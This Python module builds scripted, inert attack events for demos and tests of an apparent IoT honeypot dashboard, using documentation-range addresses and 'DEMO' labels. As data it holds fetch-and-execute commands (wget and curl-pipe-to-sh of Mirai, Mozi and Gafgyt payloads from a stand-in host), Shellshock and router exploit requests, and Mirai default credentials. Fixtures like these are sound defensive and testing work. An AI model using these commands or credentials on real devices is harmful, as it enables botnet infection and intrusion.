"""Safe, scripted attack scenarios for demos, seeding, and tests.

All addresses come from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24), which are never routable on the real Internet,
and every event is labelled with a ``DEMO`` sensor name so it can always be
filtered out of real telemetry.
"""

from __future__ import annotations

import random
from typing import Any

PAYLOAD_HOST = "203.0.113.99"
Step = tuple[dict[str, Any], float]  # (event, seconds to wait before it)

SCENARIOS: dict[str, dict[str, str]] = {
    "mirai_outbreak": {
        "title": "Mirai-style botnet outbreak",
        "description": "Recon sweep -> default-credential Telnet brute force -> BusyBox dropper pulling a Mirai binary.",
    },
    "router_rce": {
        "title": "Router exploit wave (HTTP RCE)",
        "description": "GPON / Shellshock-style command injection against the router web UI with Mozi payload staging.",
    },
    "recon_sweep": {
        "title": "Low-and-slow IoT reconnaissance",
        "description": "Port sweep, MQTT broker probing and device fingerprinting from a single scanner.",
    },
    "full_kill_chain": {
        "title": "Full kill chain (all of the above)",
        "description": "Interleaves every scenario to show recon, access, execution and C2 in one live run.",
    },
}


def _ev(ip, protocol, etype, sensor, port, *, failed=0, ports=1, user="", pw="", cmd="", url="", raw="", sid=""):
    return {
        "source_ip": ip, "protocol": protocol, "event_type": etype, "sensor_name": f"DEMO {sensor}",
        "destination_port": port, "failed_logins": failed, "unique_ports": ports,
        "username": user, "password": pw, "shell_command": cmd, "payload_url": url,
        "raw_payload": raw, "session_id": sid,
    }


_DEFAULT_PAIRS = [("root", "xc3511"), ("admin", "admin"), ("root", "vizxv"), ("user", "user"),
                  ("root", "888888"), ("support", "support"), ("admin", "1234"), ("ubnt", "ubnt")]


def mirai_outbreak(rng: random.Random) -> list[Step]:
    steps: list[Step] = [
        (_ev("192.0.2.14", "tcp", "port_scan", "Perimeter Port Monitor", 0, ports=rng.randint(24, 48),
             raw="SYN sweep 23,2323,22,80,8080,1883,554,37215"), 0.6)
    ]
    for ip in ("198.51.100.23", "198.51.100.57", "203.0.113.41"):
        user, pw = rng.choice(_DEFAULT_PAIRS)
        steps.append((_ev(ip, "telnet", "authentication", "Telnet Sensor", 2323,
                          failed=rng.randint(14, 42), user=user, pw=pw,
                          raw=f"attempts={user}:{pw} authenticated=False"), 0.9))
    for ip in ("203.0.113.77", "198.51.100.91"):
        steps.append((_ev(ip, "telnet", "command_execution", "Telnet Sensor", 2323, failed=2,
                          user="root", pw="xc3511",
                          cmd=f"cd /tmp\nwget http://{PAYLOAD_HOST}/bins/mirai.arm7 -O .m\nchmod 777 .m\n./.m telnet.iot",
                          sid="demo-" + ip.split(".")[-1]), 1.1))
    steps.append((_ev("203.0.113.77", "telnet", "command_execution", "Telnet Sensor", 2323, failed=0,
                      user="root", pw="xc3511", cmd="/bin/busybox MIRAI", sid="demo-77b"), 0.8))
    return steps


def router_rce(rng: random.Random) -> list[Step]:
    return [
        (_ev("192.0.2.201", "http", "command_execution", "Router HTTP Sensor", 8088, failed=1,
             cmd=f"wget http://{PAYLOAD_HOST}/mozi.m -O /tmp/mozi.m; chmod +x /tmp/mozi.m; /tmp/mozi.m",
             raw="POST /GponForm/diag_Form?images/ HTTP/1.1\nUser-Agent: Hello, World\nexploit_hint=CVE-2018-10562"), 0.8),
        (_ev("198.51.100.188", "http", "command_execution", "Router HTTP Sensor", 8088, failed=0,
             cmd="/bin/sh -c 'curl -s http://203.0.113.99/x.sh | sh'",
             raw="GET /cgi-bin/.%2e/.%2e/bin/sh HTTP/1.1\nexploit_hint=CVE-2021-41773"), 1.0),
        (_ev("198.51.100.188", "http", "command_execution", "Router HTTP Sensor", 8088,
             cmd="() { :;}; /bin/bash -c 'cd /tmp; wget http://203.0.113.99/gafgyt.sh; sh gafgyt.sh'",
             raw="GET /cgi-bin/status HTTP/1.1\nUser-Agent: () { :;};\nexploit_hint=CVE-2014-6271"), 1.0),
    ]


def recon_sweep(rng: random.Random) -> list[Step]:
    return [
        (_ev("192.0.2.14", "tcp", "port_scan", "Perimeter Port Monitor", 0, ports=rng.randint(30, 60)), 0.5),
        (_ev("198.51.100.140", "mqtt", "authentication", "MQTT Broker Sensor", 18830, failed=1, user="admin", pw="admin",
             raw="client_id=scanner-01 topics=['$SYS/#', '#']"), 0.8),
        (_ev("198.51.100.140", "ssh", "command_execution", "SSH Sensor", 2222, failed=1, user="pi", pw="raspberry",
             cmd="uname -a\ncat /proc/cpuinfo\nid", sid="demo-recon"), 0.9),
        (_ev("198.51.100.140", "http", "http_probe", "Router HTTP Sensor", 8088, ports=3,
             raw="GET /HNAP1/ HTTP/1.1"), 0.7),
    ]


def build_scenario(name: str, seed: int = 0) -> list[Step]:
    rng = random.Random(seed or None)
    if name == "mirai_outbreak":
        return mirai_outbreak(rng)
    if name == "router_rce":
        return router_rce(rng)
    if name == "recon_sweep":
        return recon_sweep(rng)
    if name == "full_kill_chain":
        parts = [recon_sweep(rng), mirai_outbreak(rng), router_rce(rng)]
        merged: list[Step] = []
        for i in range(max(len(p) for p in parts)):
            for part in parts:
                if i < len(part):
                    merged.append(part[i])
        return merged
    raise KeyError(name)
